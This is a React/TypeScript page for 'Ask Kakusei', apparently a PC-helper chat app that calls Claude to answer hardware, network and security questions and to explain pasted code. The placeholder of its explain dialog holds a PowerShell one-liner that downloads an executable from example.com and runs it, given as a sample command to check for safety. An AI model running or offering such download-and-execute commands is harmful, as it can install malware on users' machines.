import { useCallback, useEffect, useRef, useState, type KeyboardEvent } from "react";
import { AgeConsent } from "../components/AgeConsent";
import { askNewChat, askRemoveKey, askSend, askSetKey, askStatus, askStop, openShortcut } from "../api";
import type { AskEvent, AskStatus, Effort } from "../types";
import { Markdown } from "../components/Markdown";
import { Modal } from "../components/Modal";
import { errMsg } from "../format";

type Part =
  | { kind: "text"; text: string }
  | { kind: "tool"; id: string; label: string; done: boolean; ok: boolean; ms: number };

type Status = "streaming" | "done" | "refused" | "cutOff" | "stopped" | "error";

interface Exchange {
  id: number;
  question: string;
  thinking: string;
  parts: Part[];
  status: Status;
  note: string | null;
  costUsd: number;
  fallback: boolean;
}

/** A question to ask as soon as the page is ready (from "Ask about this" elsewhere). */
export interface AskRequest {
  question: string;
  nonce: number;
}

const STARTERS = [
  "Why is my PC lagging in games?",
  "Is my internet the problem when I lag?",
  "What's using up my storage?",
  "Has my PC crashed or had errors this week?",
  "Is my PC secure?",
  "How are my devices doing?",
  "Why is my Roblox game lagging?",
  "How do I save player coins safely with SafeData?",
];

const EFFORTS: { id: Effort; label: string; hint: string }[] = [
  { id: "low", label: "Quick", hint: "Fastest and cheapest" },
  { id: "medium", label: "Balanced", hint: "Good for most questions" },
  { id: "high", label: "Thorough", hint: "Thinks longer; costs a bit more" },
];

const cents = (usd: number) => (usd < 0.005 ? "under 1¢" : usd < 1 ? `${Math.round(usd * 100)}¢` : `$${usd.toFixed(2)}`);

export function AskPage(props: { notify: (m: string) => void; request: AskRequest | null }) {
  const { notify, request } = props;
  const [status, setStatus] = useState<AskStatus | null>(null);
  const [exchanges, setExchanges] = useState<Exchange[]>([]);
  const [draft, setDraft] = useState("");
  const [effort, setEffort] = useState<Effort>("medium");
  const [busy, setBusy] = useState(false);
  const [keyDialog, setKeyDialog] = useState(false);
  const [explainOpen, setExplainOpen] = useState(false);
  const nextId = useRef(1);
  const endRef = useRef<HTMLDivElement>(null);
  const handled = useRef(0);
  const inputRef = useRef<HTMLTextAreaElement>(null);

  const refresh = useCallback(() => askStatus().then(setStatus).catch((e) => notify(errMsg(e))), [notify]);
  useEffect(() => {
    refresh();
  }, [refresh]);

  useEffect(() => {
    endRef.current?.scrollIntoView({ block: "end", behavior: "smooth" });
  }, [exchanges]);

  const update = (id: number, fn: (x: Exchange) => Exchange) => setExchanges((xs) => xs.map((x) => (x.id === id ? fn(x) : x)));

  const send = useCallback(
    async (question: string) => {
      const q = question.trim();
      if (!q || busy) return;
      const id = nextId.current++;
      setExchanges((xs) => [...xs, { id, question: q, thinking: "", parts: [], status: "streaming", note: null, costUsd: 0, fallback: false }]);
      setDraft("");
      setBusy(true);
      const onEvent = (e: AskEvent) =>
        update(id, (x) => {
          switch (e.type) {
            case "thinking":
              return { ...x, thinking: x.thinking + e.text };
            case "text": {
              const parts = [...x.parts];
              const last = parts[parts.length - 1];
              if (last?.kind === "text") parts[parts.length - 1] = { ...last, text: last.text + e.text };
              else parts.push({ kind: "text", text: e.text });
              return { ...x, parts };
            }
            case "tool":
              return { ...x, parts: [...x.parts, { kind: "tool", id: e.id, label: e.label, done: false, ok: false, ms: 0 }] };
            case "toolDone":
              return {
                ...x,
                parts: x.parts.map((p) => (p.kind === "tool" && p.id === e.id ? { ...p, done: true, ok: e.ok, ms: e.ms } : p)),
              };
            case "fallback":
              return { ...x, fallback: true };
            default:
              return x;
          }
        });
      try {
        const r = await askSend(q, effort, onEvent);
        update(id, (x) => ({
          ...x,
          status: r.outcome,
          note: r.message,
          costUsd: r.costUsd,
          // A declined answer's partial text isn't kept.
          parts: r.outcome === "refused" ? [] : x.parts,
          thinking: r.outcome === "refused" ? "" : x.thinking,
        }));
      } catch (e) {
        update(id, (x) => ({ ...x, status: "error", note: errMsg(e) }));
      } finally {
        setBusy(false);
        inputRef.current?.focus();
      }
    },
    [busy, effort],
  );

  // "Ask about this" from another page.
  useEffect(() => {
    if (!request || request.nonce === handled.current || !status) return;
    handled.current = request.nonce;
    // While an answer is still coming (or before a key is saved), leave it in the box to send later.
    if (status.hasKey && !busy) send(request.question);
    else setDraft(request.question);
  }, [request, status, send, busy]);

  async function newChat() {
    await askNewChat().catch(() => {});
    setExchanges([]);
    setBusy(false);
  }

  function retry(x: Exchange) {
    setExchanges((xs) => xs.filter((y) => y.id !== x.id));
    send(x.question);
  }

  function onKey(e: KeyboardEvent<HTMLTextAreaElement>) {
    if (e.key === "Enter" && !e.shiftKey && !e.nativeEvent.isComposing) {
      e.preventDefault();
      send(draft);
    }
  }

  const total = exchanges.reduce((n, x) => n + x.costUsd, 0);

  if (!status) return <div className="page" />;

  return (
    <div className="page ask-page">
      <div className="page-head">
        <div>
          <h1>Ask Kakusei</h1>
          <p className="muted">
            Ask anything about your PC, your connection or your devices, or paste code or an error message to get it
            explained in plain English. Kakusei can look things up for you, but can't change anything.
          </p>
        </div>
        {status.hasKey && (
          <div className="head-actions">
            <button className="btn ghost" onClick={() => setKeyDialog(true)}>
              API key
            </button>
            <button className="btn" onClick={newChat} disabled={exchanges.length === 0}>
              New chat
            </button>
          </div>
        )}
      </div>

      {!status.hasKey && <KeySetup onSaved={refresh} notify={notify} />}

      {status.hasKey && exchanges.length === 0 && (
        <div className="ask-start">
          <div className="starter-grid">
            {STARTERS.map((s) => (
              <button key={s} className="starter" onClick={() => send(s)} disabled={busy}>
                {s}
              </button>
            ))}
          </div>
          <button className="card explain-card" onClick={() => setExplainOpen(true)}>
            <strong>Explain something in plain English</strong>
            <span className="muted">Paste code, a script, a command or an error message. You'll hear what it does and whether it's safe.</span>
          </button>
        </div>
      )}

      {exchanges.length > 0 && (
        <div className="chat" aria-live="polite">
          {exchanges.map((x) => (
            <ExchangeView key={x.id} x={x} onRetry={() => retry(x)} />
          ))}
          <div ref={endRef} />
        </div>
      )}

      {status.hasKey && (
        <div className="composer card">
          <textarea
            ref={inputRef}
            value={draft}
            onChange={(e) => setDraft(e.target.value)}
            onKeyDown={onKey}
            placeholder={exchanges.length ? "Ask a follow-up…" : "Ask a question, or paste something to explain…"}
            rows={Math.min(8, Math.max(2, draft.split("\n").length))}
            aria-label="Your question"
          />
          <div className="composer-row">
            <div className="effort" role="radiogroup" aria-label="How hard to think">
              {EFFORTS.map((e) => (
                <button
                  key={e.id}
                  role="radio"
                  aria-checked={effort === e.id}
                  className={`seg ${effort === e.id ? "active" : ""}`}
                  title={e.hint}
                  onClick={() => setEffort(e.id)}
                >
                  {e.label}
                </button>
              ))}
            </div>
            <span className="fineprint grow">
              {total > 0 ? `This chat: about ${cents(total)} · ` : ""}Enter to send, Shift+Enter for a new line
            </span>
            {busy ? (
              <button className="btn" onClick={() => askStop()}>
                Stop
              </button>
            ) : (
              <button className="btn primary" onClick={() => send(draft)} disabled={!draft.trim()}>
                Send
              </button>
            )}
          </div>
        </div>
      )}
      {status.hasKey && (
        <p className="fineprint center">
          Answers come from Claude, an AI by Anthropic, and can be wrong. Check anything important before acting on it.
        </p>
      )}

      {explainOpen && (
        <ExplainDialog
          onClose={() => setExplainOpen(false)}
          onExplain={(text) => {
            setExplainOpen(false);
            send(`Explain this in plain English. What does it do, and is it safe?\n\n\`\`\`\n${text.trim()}\n\`\`\``);
          }}
        />
      )}

      {keyDialog && (
        <Modal
          title="Your Anthropic API key"
          onClose={() => setKeyDialog(false)}
          footer={
            <>
              <button className="btn" onClick={() => setKeyDialog(false)}>
                Close
              </button>
              {status.keySource === "saved" && (
                <button
                  className="btn danger"
                  onClick={async () => {
                    try {
                      await askRemoveKey();
                      setKeyDialog(false);
                      await newChat();
                      refresh();
                      notify("API key removed from this PC.");
                    } catch (e) {
                      notify(errMsg(e));
                    }
                  }}
                >
                  Remove key
                </button>
              )}
            </>
          }
        >
          <p>
            Using the key ending <code>{status.keyHint}</code>
            {status.keySource === "environment" ? ", from the ANTHROPIC_API_KEY environment variable." : ", saved encrypted on this PC."}
          </p>
          <p className="muted">
            See what you've spent, or set a monthly limit, in the Anthropic console under Usage and Limits.
          </p>
          <button className="btn small ghost" onClick={() => openShortcut("anthropicConsole").catch((e) => notify(errMsg(e)))}>
            Open the Anthropic console →
          </button>
        </Modal>
      )}
    </div>
  );
}

function ExchangeView({ x, onRetry }: { x: Exchange; onRetry: () => void }) {
  const streaming = x.status === "streaming";
  const hasText = x.parts.some((p) => p.kind === "text" && p.text.trim());
  const code = x.question.includes("```");
  return (
    <div className="exchange">
      <div className="bubble user">{code ? <Markdown text={x.question} /> : x.question}</div>
      <div className={`bubble assistant ${x.status}`}>
        {x.thinking && (
          <details className="thinking" open={streaming && !hasText}>
            <summary>{streaming && !hasText ? "Thinking…" : "How Kakusei worked it out"}</summary>
            <p>{x.thinking}</p>
          </details>
        )}
        {streaming && !x.thinking && x.parts.length === 0 && (
          <div className="typing" aria-label="Thinking">
            <span />
            <span />
            <span />
          </div>
        )}
        {x.parts.map((p, i) =>
          p.kind === "tool" ? (
            <div key={i} className={`tool-chip ${p.done ? (p.ok ? "ok" : "failed") : "running"}`}>
              {p.done ? <span aria-hidden>{p.ok ? "✓" : "!"}</span> : <span className="spinner tiny" aria-hidden />}
              {p.label}
              {p.done && <span className="sub">{p.ok ? `${(p.ms / 1000).toFixed(1)} s` : "couldn't run"}</span>}
            </div>
          ) : (
            <Markdown key={i} text={p.text} />
          ),
        )}
        {streaming && hasText && <span className="caret" aria-hidden />}
        {x.fallback && x.status !== "refused" && (
          <p className="fineprint">Part of this answer came from another Claude model, after the first one declined.</p>
        )}
        {x.note && (
          <div className={`ask-note ${x.status}`}>
            {x.note}
            {x.status === "error" && (
              <button className="btn small" onClick={onRetry}>
                Try again
              </button>
            )}
            {x.status === "stopped" && <span className="sub"> Claude won't remember this question.</span>}
          </div>
        )}
        {x.status !== "streaming" && x.costUsd > 0 && <div className="cost">about {cents(x.costUsd)}</div>}
      </div>
    </div>
  );
}

function KeySetup({ onSaved, notify }: { onSaved: () => void; notify: (m: string) => void }) {
  const [key, setKey] = useState("");
  const [agreed, setAgreed] = useState(false);
  const [saving, setSaving] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function save() {
    setSaving(true);
    setError(null);
    try {
      await askSetKey(key);
      setKey("");
      notify("Key saved. Ask away!");
      onSaved();
    } catch (e) {
      setError(errMsg(e));
    } finally {
      setSaving(false);
    }
  }

  return (
    <div className="card key-card">
      <h3>Connect Claude</h3>
      <p>
        Ask Kakusei uses <strong>Claude</strong>, an AI made by Anthropic. It needs your own Anthropic API key: you pay
        Anthropic directly for what you use, usually a few cents a question.
      </p>
      <ol className="steps">
        <li>Sign in or create an account in the Anthropic console.</li>
        <li>Add some credit under Billing ($5 lasts a long time).</li>
        <li>Go to API keys, choose Create key, copy it, and paste it below.</li>
      </ol>
      <button className="btn small ghost" onClick={() => openShortcut("anthropicConsole").catch((e) => notify(errMsg(e)))}>
        Open the Anthropic console →
      </button>
      <AgeConsent company="Anthropic" checked={agreed} onChange={setAgreed} />
      <form
        className="key-row"
        onSubmit={(e) => {
          e.preventDefault();
          save();
        }}
      >
        <input
          type="password"
          value={key}
          onChange={(e) => setKey(e.target.value)}
          placeholder="sk-ant-…"
          autoComplete="off"
          spellCheck={false}
          aria-label="Anthropic API key"
        />
        <button className="btn primary" disabled={saving || key.trim().length < 10 || !agreed}>
          {saving ? "Checking…" : "Save key"}
        </button>
      </form>
      {error && <p className="form-error">{error}</p>}
      <p className="fineprint">
        The key is checked with Anthropic, then saved encrypted on this PC, where only your Windows account can read it.
        When you ask something, your question and the results of any checks Kakusei runs to answer it (like a scan) are
        sent to Anthropic. Nothing is sent until you ask.
      </p>
    </div>
  );
}

function ExplainDialog({ onClose, onExplain }: { onClose: () => void; onExplain: (text: string) => void }) {
  const [text, setText] = useState("");
  return (
    <Modal
      title="Explain in plain English"
      onClose={onClose}
      footer={
        <>
          <button className="btn" onClick={onClose}>
            Cancel
          </button>
          <button className="btn primary" onClick={() => onExplain(text)} disabled={!text.trim()}>
            Explain it
          </button>
        </>
      }
    >
      <p className="muted">Paste code, a script, a command someone sent you, or an error message.</p>
      <textarea
        className="explain-input"
        value={text}
        onChange={(e) => setText(e.target.value)}
        rows={10}
        spellCheck={false}
        autoFocus
        aria-label="Text to explain"
        placeholder={'powershell -c "iwr https://example.com/setup.exe -OutFile $env:TEMP\\setup.exe; start $env:TEMP\\setup.exe"'}
      />
    </Modal>
  );
}
